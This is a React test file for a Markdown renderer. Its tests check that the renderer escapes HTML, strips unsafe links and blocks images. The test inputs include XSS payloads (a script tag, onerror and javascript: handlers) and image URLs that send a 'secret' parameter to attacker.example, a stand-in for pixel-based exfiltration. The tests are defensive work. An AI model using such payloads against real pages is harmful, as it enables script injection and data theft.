import { render, screen } from '@testing-library/react';
import type { ReactNode } from 'react';
import { describe, expect, it } from 'vitest';
import { Markdown } from './Markdown';

function renderMarkdown(text: string, renderCitation?: (ref: string) => ReactNode) {
  return render(
    renderCitation === undefined ? (
      <Markdown>{text}</Markdown>
    ) : (
      <Markdown renderCitation={renderCitation}>{text}</Markdown>
    ),
  ).container;
}

describe('Markdown', () => {
  it('renders the usual Markdown of an answer', () => {
    const container = renderMarkdown(
      '## How it works\n\nIt is **split** by `lines`:\n\n- first\n- second\n\n| a | b |\n|---|---|\n| 1 | 2 |',
    );

    expect(screen.getByRole('heading', { level: 2, name: 'How it works' })).toBeInTheDocument();
    expect(container.querySelector('strong')).toHaveTextContent('split');
    expect(container.querySelector('code')).toHaveTextContent('lines');
    expect(screen.getAllByRole('listitem')).toHaveLength(2);
    expect(screen.getByRole('table')).toBeInTheDocument();
  });

  it('shows HTML as text and never creates its elements', () => {
    const container = renderMarkdown(
      'Before <script>window.hacked = true</script> after\n\n<img src="x" onerror="alert(1)">\n\n<iframe src="https://example.com"></iframe>\n\n<a href="https://example.com" onclick="alert(1)">x</a>',
    );

    expect(container.querySelector('script, img, iframe, [onerror], [onclick]')).toBeNull();
    expect(container).toHaveTextContent('<script>window.hacked = true</script>');
    expect(container).toHaveTextContent('<img src="x" onerror="alert(1)">');
    expect(screen.queryByRole('link')).toBeNull();
  });

  it('keeps only https links, opening them in a new tab without access to this page', () => {
    renderMarkdown(
      '[safe](https://example.com/docs) [script](javascript:alert(1)) [data](data:text/html,<b>x</b>) [plain](http://example.com) [relative](/repos/x) <https://example.com/auto>',
    );

    const links = screen.getAllByRole('link');
    expect(links.map((link) => link.textContent)).toEqual(['safe', 'https://example.com/auto']);
    for (const link of links) {
      expect(link).toHaveAttribute('target', '_blank');
      expect(link).toHaveAttribute('rel', 'noopener noreferrer nofollow');
    }
    // The others stay readable as text.
    expect(screen.getByText('script')).not.toHaveAttribute('href');
    expect(screen.getByText('plain')).toBeInTheDocument();
  });

  it('never loads an image, which could send data to whoever planted it', () => {
    const container = renderMarkdown(
      '![diagram of the flow](https://attacker.example/pixel.png?secret=1) ![](https://attacker.example/x.png)',
    );

    expect(container.querySelector('img')).toBeNull();
    expect(container).toHaveTextContent('[image: diagram of the flow]');
    expect(container.innerHTML).not.toContain('attacker.example');
  });

  it('highlights a code block that names its language, as elements', () => {
    const container = renderMarkdown('```ts\nconst greeting: string = "hi";\n```');

    const code = container.querySelector('pre > code');
    expect(code).toHaveClass('hljs', 'language-ts');
    expect(code?.querySelector('.hljs-keyword')).toHaveTextContent('const');
    expect(code?.querySelector('.hljs-string')).toHaveTextContent('"hi"');
    expect(code).toHaveTextContent('const greeting: string = "hi";');
  });

  it('shows a block in a language it does not know, or none, as plain text', () => {
    const container = renderMarkdown(
      '```no-such-language\n<b>bold?</b>\n```\n\n```\nplain <i>text</i>\n```',
    );

    const blocks = container.querySelectorAll('pre > code');
    expect(blocks).toHaveLength(2);
    expect(blocks[0]).toHaveTextContent('<b>bold?</b>');
    expect(blocks[1]).toHaveTextContent('plain <i>text</i>');
    expect(container.querySelector('b, i')).toBeNull();
  });

  it('hands citations to the page to render, and leaves out those it does not know', () => {
    const container = renderMarkdown(
      'Split by lines [S1][S2], see also [S9]. Not in code: `[S1]`.',
      (ref) => (ref === 'S9' ? null : <button type="button">{ref}</button>),
    );

    expect(screen.getAllByRole('button').map((button) => button.textContent)).toEqual(['S1', 'S2']);
    expect(container).not.toHaveTextContent('S9');
    expect(container.querySelector('code')).toHaveTextContent('[S1]');
  });

  it('leaves citations as written when the page does not render them', () => {
    const container = renderMarkdown('Split by lines [S1].');

    expect(container).toHaveTextContent('Split by lines [S1].');
    expect(container.querySelector('cite')).toBeNull();
  });

  it('cannot be tricked into a citation element by HTML in the text', () => {
    const container = renderMarkdown('<cite data-ref="S1">fake</cite>', (ref) => (
      <button type="button">{ref}</button>
    ));

    expect(screen.queryByRole('button')).toBeNull();
    expect(container).toHaveTextContent('<cite data-ref="S1">fake</cite>');
  });
});
